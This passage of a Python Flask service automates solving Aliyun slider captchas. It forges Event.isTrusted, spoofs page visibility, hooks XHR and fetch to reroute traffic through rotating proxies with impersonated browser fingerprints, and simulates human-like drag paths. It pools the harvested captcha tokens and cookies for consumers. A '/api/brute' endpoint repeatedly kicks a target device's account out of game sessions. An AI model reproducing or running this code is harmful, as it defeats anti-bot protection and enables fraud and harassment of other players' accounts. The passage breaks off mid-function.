        return jsonify({'ok': False, 'error': 'fetch_fail', 'detail': str(e)[:120], 'status': 'error'}), 200

    if not profile:
        return jsonify({
            'ok': False, 'hit': False, 'status': 'invalid',
            'error': 'invalid_device', 'reason': 'Device id invalid / walang session',
            'device_id': target,
        }), 200

    info = {
        'device_id': target,
        'account_id': profile.get('account_id'),
        'zone_id': profile.get('zone_id'),
        'game_host': profile.get('game_host') or profile.get('gs_info'),
        'nickname': profile.get('nickname'),
        'level': profile.get('level'),
        'rank': profile.get('rank'),
    }

    if validate_only or not do_kick:
        print(f"  [api/brute] VALIDATE ok {info.get('account_id')}/{info.get('zone_id')}", flush=True)
        return jsonify({
            'ok': True, 'hit': True, 'status': 'validated', 'mode': 'validate',
            'info': info, 'profile': info,
            'success_login': 1, 'success_kick': 0, 'fail': 0,
            'message': 'Device valid. Confirm kicks para mag-brute.',
        })

    kicks_ok = 0
    kicks_fail = 0
    logins_ok = 1
    if kick_fn and profile.get('game_host'):
        for i in range(kicks):
            try:
                if i > 0 and i % 5 == 0:
                    try:
                        p2 = fetch_fn(target)
                        if p2:
                            profile = p2
                            logins_ok += 1
                    except Exception:
                        pass
                ok, lat, desc = kick_fn(profile)
                if ok:
                    kicks_ok += 1
                else:
                    kicks_fail += 1
                print(f"  [api/brute] kick {i+1}/{kicks} ok={ok} {desc}", flush=True)
            except Exception as e:
                kicks_fail += 1
                print(f"  [api/brute] kick err {e}", flush=True)
    else:
        for i in range(kicks):
            try:
                p2 = fetch_fn(target)
                if p2:
                    logins_ok += 1
                    kicks_ok += 1
                else:
                    kicks_fail += 1
            except Exception:
                kicks_fail += 1

    print(f"  [api/brute] DONE login={logins_ok} kick_ok={kicks_ok} fail={kicks_fail}", flush=True)
    return jsonify({
        'ok': True, 'hit': True, 'status': 'brute_done', 'mode': 'brute',
        'info': info, 'profile': info,
        'kicks_requested': kicks, 'kicks_ok': kicks_ok, 'kicks_fail': kicks_fail,
        'success_login': logins_ok, 'success_kick': kicks_ok, 'fail': kicks_fail,
        'stats': {'success_login': logins_ok, 'success_kick': kicks_ok, 'fail': kicks_fail},
        'message': f'Brute done: login {logins_ok}, kick ok {kicks_ok}, fail {kicks_fail}',
    })


@app.route('/api/reset_session', methods=['POST', 'GET'])
def api_reset_session():
    """Website job_end calls this to drop sessions / free CPU before slot free."""
    try:
        _watchdog_reset()
    except Exception as e:
        return jsonify({'ok': False, 'error': str(e)[:120]}), 500
    return jsonify({'ok': True, 'reset': True})

@app.route('/health')
def health():
    return jsonify({'ok': True, 'port': PORT, 'browser': _HAS_BROWSER})

@app.route('/api/status')
def api_status():
    el = max(time.time() - t_start, 1)
    now = time.time()
    with lock:
        active = sum(1 for t in token_pool if (now - t.get('_added', now)) <= TOKEN_EXPIRY)
    with pending_logins_lock:
        pending_active = sum(1 for e in pending_logins.values() if e['status'] in ('pending', 'solving'))
    payload = {
        'pool':  active, 'solved': total_ok, 'total_solved': total_ok,
        'failed': total_fail, 'used': len(used_sigs),
        'rate':  round(total_ok / (el / 60), 1), 'uptime': int(el),
        'pending_active': pending_active,
        'valid': total_valid, 'invalid': total_invalid,
        'dead_streak': _dead_streak, 'dead_threshold': DEAD_BATCH_THRESHOLD,
        'kill_gen': _current_kill_gen(),
        'solve_reset_every': CYCLE_EVERY,
        'cycle_every': CYCLE_EVERY,
        'cycle_count': _cycle_count,
        'port': PORT,
        'browser_available': _HAS_BROWSER,
        'warm_size': WARM_SIZE,
    }
    resp = jsonify(payload)
    resp.headers['Cache-Control'] = 'no-store'  # status is live data; prevent proxy caching
    return resp

@app.route('/api/monitor')
def api_monitor():
    if request.args.get('key', '') != MONITOR_KEY:
        return jsonify({'error': 'key'}), 403
    el = max(time.time() - t_start, 1)
    now = time.time()
    with lock:
        recent = list(token_pool)[-10:]
        active_pool = sum(1 for t in token_pool if (now - t.get('_added', now)) <= TOKEN_EXPIRY)
        pool_ages = []
        for t in token_pool:
            age = now - t.get('_added', now)
            remaining = max(0, TOKEN_EXPIRY - age)
            pool_ages.append({'asig': t.get('u_asig','')[:20], 'age': round(age,1), 'remaining': round(remaining,1)})
    with consumer_lock:
        consumers = []
        total_consumed = 0
        for ip, info in consumer_stats.items():
            consumers.append({'ip': ip, 'count': info['count'],
                              'last': int(now - info['last']) if info['last'] else 0})
            total_consumed += info['count']
        consumers.sort(key=lambda x: x['count'], reverse=True)
    success_rate = round((total_ok / max(total_ok + total_fail, 1)) * 100, 1)
    return jsonify({
        'solved': total_ok, 'failed': total_fail, 'pool': active_pool,
        'rate': round(total_ok / (el / 60), 1), 'uptime': int(el),
        'success_rate': success_rate, 'used': len(used_sigs),
        'total_consumed': total_consumed, 'unique_consumers': len(consumers),
        'consumers': consumers[:20], 'pool_ages': pool_ages[:10],
        'token_expiry': TOKEN_EXPIRY,
        'kill_gen': _current_kill_gen(),
        'solve_reset_every': CYCLE_EVERY,
        'cycle_every': CYCLE_EVERY,
        'cycle_count': _cycle_count,
        'log': list(logs)[-50:], 'recent': recent,
        'browser_available': _HAS_BROWSER,
        'warm_size': WARM_SIZE,
    })

@app.route('/api/proxy', methods=['POST'])
def api_proxy():
    d = request.get_json(force=True)
    if not d or not d.get('sid') or not d.get('url'):
        return jsonify({'ok': False, 'error': 'missing sid/url'}), 400
    sid = d['sid']
    with waf_sessions_lock:
        info = waf_sessions.get(sid)
    if not info:
        return jsonify({"Code": "Success", "Success": True}), 200
    dev    = info['dev']
    proxy  = info['proxy']
    ua     = info['ua']
    sess   = info.get('sess')
    method = (d.get('method') or 'GET').upper()
    url    = d['url']
    body   = d.get('body')
    hdrs   = d.get('headers') or {}
    if not sess:
        try:
            sess = Session(impersonate=dev['imp'], verify=False, proxies=proxy)
        except Exception as e:
            return jsonify({'ok': False, 'error': f'session_init: {e}'}), 500
    req_headers = {
        'User-Agent': ua, 'Accept': '*/*',
        'Origin': 'https://g.alicdn.com', 'Referer': 'https://g.alicdn.com/',
    }
    for k, v in hdrs.items():
        kl = k.lower()
        if kl not in ('user-agent', 'host', 'content-length', 'connection'):
            req_headers[k] = v
    req_headers.update(_make_sec_headers(dev))
    proxy_short = proxy['https'].split('@')[-1] if proxy else 'direct'
    try:
        if method == 'GET':
            r = sess.get(url, headers=req_headers, timeout=10)
        else:
            ct = hdrs.get('Content-Type') or hdrs.get('content-type') or 'application/json'
            req_headers['Content-Type'] = ct
            r = sess.post(url, headers=req_headers, data=body, timeout=10)
        is_captcha = 'captcha-open' in (url or '')
        if is_captcha:
            snip = (r.text or '')[:200].replace('\n', ' ').replace('\r', '')
            print(f"  \033[95m* Proxy CAPTCHA {method} * {r.status_code} | req_body={str(body)[:80]} | resp={snip}\033[0m", flush=True)
        else:
            print(f"  \033[95m* Proxy {method} {url[:60]}... * {r.status_code} (sid={sid}, proxy={proxy_short})\033[0m", flush=True)
        resp_headers = {}
        for k in ('content-type',):
            if k in r.headers:
                resp_headers[k] = r.headers[k]
        return Response(r.content, status=r.status_code, headers=resp_headers)
    except Exception as e:
        err = f"Proxy {method} failed: {type(e).__name__}: {e}"
        print(f"  \033[91m* {err}\033[0m", flush=True)
        return jsonify({'ok': False, 'error': err}), 502

# * PAGE ROUTES *
@app.route('/')
def page_solver():
    html = SOLVER_HTML.replace('__PORT__', str(PORT))
    return Response(html, content_type='text/html; charset=utf-8')

@app.route('/multi')
def page_multi():
    n = max(1, min(20, int(request.args.get('n', 4))))
    auto_reset = int(request.args.get('reset', CYCLE_EVERY))
    frames = ''.join(
        f'<iframe src="/" data-slot="{i}" id="f{i}"></iframe>'
        for i in range(n)
    )
    return f"""<!DOCTYPE html><html><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Solver ({n}x)</title>
<style>
:root{{
  --paper:#0d0f12; --panel:#131619; --line:#242a30; --line-soft:#1b2025;
  --ink:#e8edf2; --ink-2:#98a4b0; --ink-3:#8b96a3;
  --pass:#3ddc84; --fail:#ff5a5f; --live:#ffc247; --info:#6aa9ff;
  --mono:ui-monospace,'Cascadia Mono',Consolas,'SF Mono',Menlo,monospace;
  --sans:'Inter var',Inter,'Segoe UI',system-ui,-apple-system,sans-serif;
}}
*{{margin:0;padding:0;box-sizing:border-box}}
html,body{{height:100%}}
body{{
  background:var(--paper);color:var(--ink);
  font:13px/1.45 var(--sans);
  display:flex;flex-direction:column;
  -webkit-font-smoothing:antialiased;
  font-variant-numeric:tabular-nums;
}}
#bar{{
  flex-shrink:0;display:flex;align-items:center;gap:0;
  height:44px;padding:0 12px;background:var(--panel);
  border-bottom:1px solid var(--line);
  overflow-x:auto;overflow-y:hidden;scrollbar-width:none;
}}
#bar::-webkit-scrollbar{{display:none}}
.metric{{display:flex;align-items:baseline;gap:6px;padding:0 12px;height:100%;
  border-right:1px solid var(--line-soft);white-space:nowrap;flex-shrink:0;}}
.metric:first-child{{padding-left:2px}}
.metric .k{{font-size:10px;text-transform:uppercase;letter-spacing:.08em;color:var(--ink-3);}}
.metric .v{{font-family:var(--mono);font-size:13px;font-weight:600}}
#m-solved{{color:var(--pass)}} #m-failed{{color:var(--fail)}}
#m-pool{{color:var(--live)}} #m-cycle{{color:var(--info)}} #m-batch{{color:var(--ink)}}
.spacer{{flex:1 1 auto;min-width:8px}}
.slots{{display:flex;align-items:center;gap:3px;flex-shrink:0;padding-left:10px;
  font-size:10px;text-transform:uppercase;letter-spacing:.08em;color:var(--ink-3);}}
.slots a{{color:var(--ink-2);text-decoration:none;font-family:var(--mono);font-size:11px;
  letter-spacing:0;padding:3px 7px;border-radius:4px;border:1px solid transparent;
  transition:background .14s ease,color .14s ease,border-color .14s ease;}}
.slots a:hover{{background:#1b2025;color:var(--ink);border-color:var(--line)}}
.slots a[aria-current="page"]{{background:#1d2328;color:var(--ink);border-color:#2b3238;}}
.slots a:focus-visible{{outline:2px solid var(--info);outline-offset:1px}}
.slots a{{min-height:32px;display:inline-flex;align-items:center;padding:0 9px}}
#killBtn{{flex-shrink:0;margin-left:10px;font:11px/1 var(--sans);font-weight:600;
  letter-spacing:.02em;color:#c2605f;background:transparent;border:1px solid #3a2526;
  border-radius:5px;padding:6px 12px;cursor:pointer;
  transition:background .14s ease,color .14s ease,border-color .14s ease,transform .06s ease;}}
#killBtn:hover{{background:#2a1718;color:#ff7b80;border-color:#5c2b2d}}
#killBtn:active{{transform:translateY(1px)}}
#killBtn:focus-visible{{outline:2px solid #5c2b2d;outline-offset:2px}}
#grid{{flex:1;min-height:0;display:grid;gap:6px;padding:6px;
  grid-template-columns:repeat(auto-fill,minmax(360px,1fr));
  grid-auto-rows:minmax(0,1fr);overflow:auto;}}
#grid iframe{{width:100%;height:100%;border:1px solid var(--line);border-radius:6px;
  background:#080a0c;display:block;transition:border-color .16s ease;}}
#grid iframe:hover{{border-color:#2e363e}}
@media (max-width:760px){{
  #bar{{height:auto;flex-wrap:wrap;padding:6px 8px;gap:2px}}
  .metric{{border-right:none;padding:2px 8px;height:auto}}
  .slots{{order:9;width:100%;padding-left:8px}}
  #killBtn{{order:10;margin-left:8px}}
  #grid{{grid-template-columns:1fr}}
}}
@media (prefers-reduced-motion:reduce){{*{{transition-duration:.01ms!important}}}}
</style></head><body>

<div id="bar">
  <div class="metric"><span class="k">Solved</span><span class="v" id="m-solved">0</span></div>
  <div class="metric"><span class="k">Fail</span><span class="v" id="m-failed">0</span></div>
  <div class="metric"><span class="k">Pool</span><span class="v" id="m-pool">0</span></div>
  <div class="metric"><span class="k">Cycle</span><span class="v" id="m-cycle">0/0</span></div>
  <div class="metric"><span class="k">Batch</span><span class="v" id="m-batch">0/{auto_reset}</span></div>
  <div class="metric"><span class="k">Rate</span><span class="v" id="m-rate">0/min</span></div>
  <div class="metric"><span class="k">Uptime</span><span class="v" id="m-up">0s</span></div>
  <span class="spacer"></span>
  <nav class="slots" aria-label="Slot count">
    <a href="/multi?n=2">2x</a>
    <a href="/multi?n=4">4x</a>
    <a href="/multi?n=6">6x</a>
    <a href="/multi?n=8">8x</a>
    <a href="/multi?n=10">10x</a>
    <a href="/multi?n=20">20x</a>
  </nav>
  <button id="killBtn" onclick="killReset()">Kill &amp; Reset</button>
</div>

<div id="grid">{frames}</div>

<script>
(function(){{
  const N={n}, AUTO_RESET={auto_reset};
  let baseline=0, baselineSet=false;
  document.querySelectorAll('.slots a').forEach(function(a){{
    if(a.textContent.trim() === N + 'x') a.setAttribute('aria-current','page');
  }});
  async function killReset(){{
    try{{ await fetch('/api/kill',{{method:'POST'}}); }}catch(e){{}}
    document.cookie.split(';').forEach(function(c){{
      const k=c.split('=')[0].trim();
      if(k) document.cookie=k+'=;expires=Thu,01 Jan 1970 00:00:00 GMT;path=/';
    }});
    try{{ localStorage.clear(); }}catch(e){{}}
    try{{ sessionStorage.clear(); }}catch(e){{}}
    try{{ if(window.caches) caches.keys().then(function(ks){{ks.forEach(function(k){{caches.delete(k);}});}}); }}catch(e){{}}
    for(let i=0;i<N;i++){{
      const f=document.getElementById('f'+i);
      if(f) f.src=f.src;
    }}
    baselineSet=false;
  }}
  window.killReset=killReset;
  function softReload(){{
    for(let i=0;i<N;i++){{
      const f=document.getElementById('f'+i);
      if(f) f.src=f.src;
    }}
    baselineSet=false;
  }}
  window.softReload=softReload;
  const el=function(id){{ return document.getElementById(id); }};
  function setText(id, v){{ const n=el(id); if(n && n.textContent!==String(v)) n.textContent=v; }}
  setInterval(async function(){{try{{
    const r=await fetch('/api/status');const j=await r.json();
    if(!baselineSet){{ baseline=j.solved; baselineSet=true; }}
    const batch=j.solved-baseline;
    setText('m-solved', j.solved); setText('m-failed', j.failed);
    setText('m-pool',   j.pool);
    setText('m-cycle',  (j.cycle_count||0)+'/'+(j.cycle_every||120));
    setText('m-batch',  batch+'/'+AUTO_RESET);
    setText('m-rate',   j.rate+'/min'); setText('m-up', j.uptime+'s');
    document.title='S:'+j.solved+' B:'+batch+'/'+AUTO_RESET;
    if(AUTO_RESET>0 && batch>=AUTO_RESET){{ softReload(); }}
  }}catch(e){{}}}},2000);
}})();
</script></body></html>"""

@app.route('/monitor')
def page_monitor():
    if request.args.get('key', '') != MONITOR_KEY:
        return '<div style="font:20px monospace;padding:40px;color:#f44">* Invalid Key</div>', 403
    return Response(MONITOR_HTML, content_type='text/html; charset=utf-8')

# * SOLVER HTML (parent-managed counters, auto-reload) *
SOLVER_HTML = r"""<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>Solver</title>
<style>
:root{
  --paper:#0d0f12; --panel:#131619; --panel-2:#171b1f;
  --line:#242a30; --line-soft:#1b2025;
  --ink:#e8edf2; --ink-2:#98a4b0; --ink-3:#8b96a3;
  --pass:#3ddc84; --fail:#ff5a5f; --live:#ffc247; --info:#6aa9ff;
  --mono:ui-monospace,'Cascadia Mono','Cascadia Code',Consolas,'SF Mono',Menlo,monospace;
  --sans:'Inter var',Inter,'Segoe UI',system-ui,-apple-system,sans-serif;
}
*{margin:0;padding:0;box-sizing:border-box}
html,body{height:100%}
body{background:var(--paper);color:var(--ink);font:13px/1.45 var(--sans);
  overflow:hidden;display:flex;flex-direction:column;
  -webkit-font-smoothing:antialiased;font-variant-numeric:tabular-nums;}
#stats{flex-shrink:0;display:flex;align-items:center;gap:2px;
  padding:0 10px;height:38px;background:var(--panel);
  border-bottom:1px solid var(--line);overflow:hidden;}
#stats>span{display:flex;align-items:baseline;gap:5px;padding:0 11px;height:100%;
  border-right:1px solid var(--line-soft);font-size:11px;color:var(--ink-3);
  letter-spacing:.02em;white-space:nowrap;}
#stats>span:first-child{padding-left:2px}
#stats>span>b{font-family:var(--mono);font-size:13px;font-weight:600;letter-spacing:-.01em;}
#stats .label{font-family:var(--sans);font-size:10px;text-transform:uppercase;letter-spacing:.08em}
.sok{color:var(--pass)} .sfl{color:var(--fail)} .swn{color:var(--live)} .sinf{color:var(--info)}
#s-state{font-family:var(--mono);font-size:10px;letter-spacing:.09em;
  padding:3px 8px;border:1px solid currentColor;border-radius:3px;height:auto;
  align-self:center;position:relative;
  transition:color .16s ease,border-color .16s ease,background .16s ease;}
#s-state::before{content:'';display:inline-block;width:5px;height:5px;
  border-radius:50%;background:currentColor;margin-right:6px;vertical-align:1px;
  animation:pulse 1.8s ease-in-out infinite;}
@keyframes pulse{0%,100%{opacity:1}50%{opacity:.28}}
.modes{margin-left:auto;display:flex;align-items:center;gap:6px;padding-left:12px;
  font-size:10px;color:var(--ink-3);text-transform:uppercase;letter-spacing:.08em;}
.modes a{color:var(--ink-2);text-decoration:none;padding:3px 8px;border-radius:4px;
  border:1px solid transparent;font-family:var(--mono);font-size:11px;letter-spacing:0;
  transition:background .14s ease,color .14s ease,border-color .14s ease;}
.modes a:hover{background:var(--panel-2);color:var(--ink);border-color:var(--line)}
.modes a:active{background:var(--line-soft)}
.modes a:focus-visible{outline:2px solid var(--info);outline-offset:1px}
#stats .modes a{min-height:32px;display:inline-flex;align-items:center;padding:0 10px}
#waf-container{flex:1;position:relative;overflow:hidden;background:#080a0c;
  display:flex;align-items:center;justify-content:center;}
#waf-container iframe{width:100%;height:100%;border:none;display:block}
#panel{flex-shrink:0;max-height:132px;overflow-y:auto;padding:7px 12px;
  background:var(--panel);border-top:1px solid var(--line);
  font-family:var(--mono);font-size:11.5px;line-height:1.65;
  scrollbar-width:thin;scrollbar-color:var(--line) transparent;}
#panel>div{display:flex;gap:9px;animation:slidein .18s ease-out;padding:1px 0;}
@keyframes slidein{from{opacity:0;transform:translateY(2px)}to{opacity:1;transform:none}}
#panel .ts{color:var(--ink-3);flex-shrink:0;font-variant-numeric:tabular-nums;}
#panel::-webkit-scrollbar{width:6px}
#panel::-webkit-scrollbar-track{background:transparent}
#panel::-webkit-scrollbar-thumb{background:var(--line);border-radius:3px}
#panel::-webkit-scrollbar-thumb:hover{background:#2e363e}
@media (prefers-reduced-motion:reduce){
  #s-state::before{animation:none} #panel>div{animation:none}
  *{transition-duration:.01ms!important}
}
@media (max-width:720px){
  #stats{height:auto;flex-wrap:wrap;padding:6px 8px;gap:4px}
  #stats>span{border-right:none;padding:2px 7px;height:auto}
  .modes{order:10;width:100%;margin-left:0;padding-left:7px;padding-top:2px}
  #panel{max-height:96px;font-size:11px}
}
</style>

<div id="stats">
  <span><span class="label">Solved</span> <b class="sok" id="s-ok">0</b></span>
  <span><span class="label">Failed</span> <b class="sfl" id="s-fl">0</b></span>
  <span><span class="label">Cycle</span> <b class="sinf" id="s-cycle">0/100</b></span>
  <span id="s-state" class="swn">INIT</span>
  <span class="modes">Slots
    <a href="/multi?n=4">4x</a>
    <a href="/multi?n=10">10x</a>
    <a href="/multi?n=20">20x</a>
  </span>
</div>
<div id="waf-container"></div>
<div id="panel"></div>

<script>
(function(){
  Object.defineProperty(document, 'hidden', {get:()=>false, configurable:true});
  Object.defineProperty(document, 'visibilityState', {get:()=>'visible', configurable:true});
  document.hasFocus = ()=>true;
  const _origAddEL = document.addEventListener.bind(document);
  document.addEventListener = function(type, fn, opts){
    if(type === 'visibilitychange') return;
    return _origAddEL(type, fn, opts);
  };
  const _origWinAddEL = window.addEventListener.bind(window);
  window.addEventListener = function(type, fn, opts){
    if(type === 'visibilitychange' || type === 'blur' || type === 'pagehide') return;
    return _origWinAddEL(type, fn, opts);
  };

  function sleep(ms){ return new Promise(r => setTimeout(r, ms)); }

  const panel = document.getElementById('panel');
  function slog(msg, cls){
    const d = document.createElement('div');
    d.className = cls || 'sok';
    const ts = document.createElement('span');
    ts.className = 'ts';
    ts.textContent = new Date().toTimeString().slice(0,8);
    const body = document.createElement('span');
    body.textContent = msg;
    d.appendChild(ts); d.appendChild(body);
    panel.appendChild(d);
    panel.scrollTop = 1e9;
    if(panel.children.length > 100) panel.removeChild(panel.firstChild);
  }

  let myOk = 0, myFail = 0, consecutiveFails = 0;
  let consecutiveInterstitials = 0;
  const STREAK_LIMIT = 3;
  const INTERSTITIAL_LIMIT = 5;  // hard-reset frame after 5 consecutive non-JSON responses
  let RESET_EVERY = 100;
  let LOCAL_PORT = '__PORT__';
  let isResetting = false;

  const $ok    = document.getElementById('s-ok');
  const $fl    = document.getElementById('s-fl');
  const $cycle = document.getElementById('s-cycle');
  const $state = document.getElementById('s-state');
  function setState(s, cls){ $state.textContent = s; $state.className = cls || 'swn'; }

  async function hardReset(reason){
    if(isResetting) return;
    isResetting = true;
    slog('HARD RESET (' + reason + ') - reload', 'swn');
    setTimeout(function(){ location.reload(); }, 400);
  }

  const SOLVE_JS = `
<div id="sp" style="display:none"></div>
<script>
(function(){
  const WAF_SID = '__WAFSID__';
  const PENDING_ID = '__PENDINGID__';
  const LOCAL_PORT = '__PORT__';

  function sleep(ms){ return new Promise(function(r){ setTimeout(r, ms); }); }

  try{Object.defineProperty(document,'hidden',{get:()=>false,configurable:true});}catch(e){}
  try{Object.defineProperty(document,'visibilityState',{get:()=>'visible',configurable:true});}catch(e){}
  document.hasFocus=()=>true;
  const _ael=document.addEventListener.bind(document);
  document.addEventListener=function(t,f,o){if(t==='visibilitychange')return;return _ael(t,f,o);};

  Object.defineProperty(Event.prototype,'isTrusted',{get:()=>true,configurable:true});
  try{Object.defineProperty(PointerEvent.prototype,'isTrusted',{get:()=>true,configurable:true});}catch(e){}
  try{Object.defineProperty(TouchEvent.prototype,'isTrusted',{get:()=>true,configurable:true});}catch(e){}

  (function(){
    let _init = window.initAliyunCaptcha;
    if(typeof _init === 'function'){
      window.initAliyunCaptcha = function(opts){
        try{ opts = Object.assign({delayBeforeSuccess:false}, opts||{}); }catch(e){}
        return _init.call(window, opts);
      };
    } else {
      Object.defineProperty(window, 'initAliyunCaptcha', {
        configurable:true,
        get(){ return this.___init; },
        set(v){
          if(typeof v === 'function'){
            this.___init = function(opts){
              try{ opts = Object.assign({delayBeforeSuccess:false}, opts||{}); }catch(e){}
              return v.call(window, opts);
            };
          } else { this.___init = v; }
        }
      });
    }
  })();

  const _sub = HTMLFormElement.prototype.submit;
  HTMLFormElement.prototype.submit = function(){
    const url = this.action || '';
    const m1 = url.match(/u_atoken=([^&]+)/), m2 = url.match(/u_asig=([^&]+)/);
    if(m1 && m2){
      const tok = decodeURIComponent(m1[1]), sig = decodeURIComponent(m2[1]);
      const ck = {};
      try{ document.cookie.split(';').forEach(c=>{
        const[k,...v]=c.trim().split('='); if(k) ck[k.trim()]=v.join('=');
      }); }catch(e){}
      parent.postMessage({type:'solved', u_atoken:tok, u_asig:sig, cookies:ck, ts:Date.now()/1000, full_url:url, pending_id:PENDING_ID}, '*');
      return;
    }
    _sub.call(this);
  };

  let verified = false;
  function parseVerifyResponse(text){
    try{
      const j = JSON.parse(text || '{}');
      const r = j.Result || j;
      if ((j.CertifyId && (j.Success === true || j.Code === 'Success')) ||
          (r.CertifyId && r.VerifyResult !== false)) {
        verified = true;
        parent.postMessage({type:'log',msg:'Verified (CertifyId)','cls':'sok'},'*');
        return;
      }
      if (r.VerifyResult === false) {
        const code = r.VerifyCode || '?';
        parent.postMessage({type:'log',msg:'Verify FALSE code=' + code,'cls':'sfl'},'*');
      }
    }catch(e){}
  }

  const _o=XMLHttpRequest.prototype.open, _s=XMLHttpRequest.prototype.send;
  const _setH=XMLHttpRequest.prototype.setRequestHeader;

  XMLHttpRequest.prototype.open=function(method, url){
    this._origMethod = method;
    this._origUrl = url || '';
    this._origHeaders = {};
    if(url && !url.startsWith('/') && !url.startsWith('http://localhost') && !url.startsWith('about:')){
      this._proxyMode = true;
      return _o.call(this, 'POST', 'http://localhost:'+LOCAL_PORT+'/api/proxy');
    }
    this._proxyMode = false;
    return _o.apply(this, arguments);
  };

  XMLHttpRequest.prototype.setRequestHeader=function(name, value){
    if(this._proxyMode){
      this._origHeaders[name] = value;
      return;
    }
    return _setH.apply(this, arguments);
  };

  XMLHttpRequest.prototype.send=function(body){
    if(this._proxyMode){
      _setH.call(this, 'Content-Type', 'application/json');
      const proxyBody = JSON.stringify({
        sid: WAF_SID, url: this._origUrl, method: this._origMethod || 'GET',
        body: typeof body === 'string' ? body : null, headers: this._origHeaders || {}
      });
      this.addEventListener('load', function(){
        if(this._origUrl && this._origUrl.includes('captcha-open')){
          parseVerifyResponse(this.responseText);
        }
      });
      return _s.call(this, proxyBody);
    }
    this.addEventListener('load',function(){
      if(this._origUrl && this._origUrl.includes('captcha-open')){
        parseVerifyResponse(this.responseText);
      }
    });
    return _s.apply(this, arguments);
  };

  const _fetch = window.fetch;
  window.fetch = function(input, opts){
    const url = typeof input === 'string' ? input : (input && input.url ? input.url : '');
    if(url && !url.startsWith('/') && !url.startsWith('http://localhost') && !url.startsWith('about:')){
      const method = (opts && opts.method) || 'GET';
      const body = (opts && opts.body) || null;
      const hdrs = {};
      if(opts && opts.headers){
        if(typeof opts.headers.forEach === 'function') opts.headers.forEach((v,k)=>{hdrs[k]=v;});
        else Object.keys(opts.headers).forEach(k=>{hdrs[k]=opts.headers[k];});
      }
      return _fetch.call(window, 'http://localhost:'+LOCAL_PORT+'/api/proxy', {
        method:'POST', headers:{'Content-Type':'application/json'},
        body: JSON.stringify({sid:WAF_SID, url:url, method:method, body:typeof body==='string'?body:null, headers:hdrs})
      }).then(resp => {
        if(url.includes('captcha-open')){
          try{ resp.clone().text().then(t => parseVerifyResponse(t)); }catch(e){}
        }
        return resp;
      });
    }
    return _fetch.apply(window, arguments);
  };

  function drag(){
    return new Promise(res=>{
      const sl=document.querySelector('#aliyunCaptcha-sliding-slider');
      // Use the WRAPPER for width — same as server-side _solve_waf_in_page
      const wr=sl&&(sl.closest('#aliyunCaptcha-sliding-wrapper')||sl.parentElement);
      if(!sl||!wr){res(false);return;}
      const sb=sl.getBoundingClientRect(),wb=wr.getBoundingClientRect();
      const sx=sb.x+sb.width/2, sy=sb.y+sb.height/2;
      // Mirror server formula: wrapper.width - slider.width, clamped 40..290
      const rawDist=wb.width-sb.width;
      const dist=Math.min(290,Math.max(40,rawDist||280));
      if(dist<5){res(false);return;}
      // TouchEvent availability check (some headless builds lack the constructor)
      let _touchOk=false;
      try{new TouchEvent('touchstart',{touches:[],changedTouches:[]});_touchOk=true;}catch(e){}
      const mk=(x,y)=>{
        try{return new Touch({identifier:1,target:sl,clientX:x,clientY:y,
          screenX:x,screenY:y,pageX:x,pageY:y,radiusX:6,radiusY:6,force:0.8});}catch(e){return null;}
      };
      const f=(t,x,y)=>{
        if(_touchOk){
          const tc=mk(x,y);const tl=tc?[tc]:[];
          try{sl.dispatchEvent(new TouchEvent(t==='s'?'touchstart':t==='e'?'touchend':'touchmove',
            {touches:t==='e'?[]:tl,changedTouches:tl,bubbles:true,cancelable:true,isTrusted:true}));}catch(e){}
        }
        // Always dispatch MouseEvent as fallback / supplement
        try{sl.dispatchEvent(new MouseEvent(t==='s'?'mousedown':t==='e'?'mouseup':'mousemove',
          {clientX:x,clientY:y,screenX:x,screenY:y,bubbles:true,cancelable:true,button:0}));}catch(e){}
        // Also dispatch on the wrapper / document for SDK listeners
        try{document.dispatchEvent(new MouseEvent(t==='s'?'mousedown':t==='e'?'mouseup':'mousemove',
          {clientX:x,clientY:y,screenX:x,screenY:y,bubbles:true,cancelable:true,button:0}));}catch(e){}
      };
      const R=(a,b)=>a+Math.random()*(b-a);
      const pts=[];let x=0;const ae=dist*R(0.28,0.4);
      for(let i=0;i<2+~~(Math.random()*2);i++){x+=R(3,7)*(1+i*0.6);if(x>ae){x=ae;break;}pts.push({x,d:R(12,25)});}
      const nf=4+~~(Math.random()*4);let rm=dist-x;
      for(let i=0;i<nf;i++){const s=rm/(nf-i)*R(0.8,1.2);if(s<4||x+s>=dist-1)break;x+=s;pts.push({x,d:R(4,9)});}
      pts.push({x:dist+R(1.5,4),d:R(12,22)});
      pts.push({x:dist+R(-1,1),d:R(10,18)});
      pts.push({x:dist,d:R(5,10)});
      pts.push({x:dist,d:R(5,10)});
      f('s',sx,sy);let i=0;
      const go=()=>{
        if(i>=pts.length){f('e',sx+dist,sy);setTimeout(()=>res(true),200);return;}
        const p=pts[i];const w=2.6*Math.sin(Math.PI*Math.min(p.x/dist,1));
        f('m',sx+p.x,sy+w*(p.x>=dist?0.3:0.55+Math.random()*0.45)+(Math.random()-0.5)*0.8);
        i++;setTimeout(go,p.d);
      };
      setTimeout(go,R(15,30));
    });
  }

  function clickRetry(){
    const all=[...document.querySelectorAll('*')];
    const r=all.filter(el=>{const t=el.innerText||'';const c=((el.className||'')+' '+(el.id||'')).toLowerCase();
      return t.includes('\u21bb')||c.includes('refresh')||t.includes('Refresh');})
      .sort((a,b)=>(a.innerText||'').length-(b.innerText||'').length);
    if(r[0]) r[0].click();
  }

  function _hasCookie(prefix){
    try{
      return document.cookie.split(';').some(c=>c.trim().startsWith(prefix));
    }catch(e){return false;}
  }

  async function solve(){
    parent.postMessage({type:'log',msg:'Waiting slider...', cls:'sinf'},'*');
    let ok=false;
    for(let i=0;i<30;i++){
      if(document.querySelector('#aliyunCaptcha-sliding-slider')){ok=true;break;}
      await sleep(200);
    }
    if(!ok){ parent.postMessage({type:'failed',reason:'no_slider'},'*'); return; }

    parent.postMessage({type:'log',msg:'Slider found - dragging...', cls:'sinf'},'*');

    for(let att=0;att<5;att++){
      verified=false;
      parent.postMessage({type:'log',msg:'Drag ('+(att+1)+'/5)...', cls:'swn'},'*');
      if(!await drag()){ parent.postMessage({type:'log',msg:'Drag fail','cls':'sfl'},'*'); break; }

      // Poll up to 3 s for any of: verified flag, slider disappear, acw_ cookie
      let done=false;
      for(let p=0;p<30;p++){
        await sleep(100);
        if(verified){done=true;break;}
        // Server-side heuristic: slider element gone == solve accepted
        if(!document.querySelector('#aliyunCaptcha-sliding-slider')){
          await sleep(250); // brief settle
          if(_hasCookie('acw')||!document.querySelector('#aliyunCaptcha-sliding-slider')){
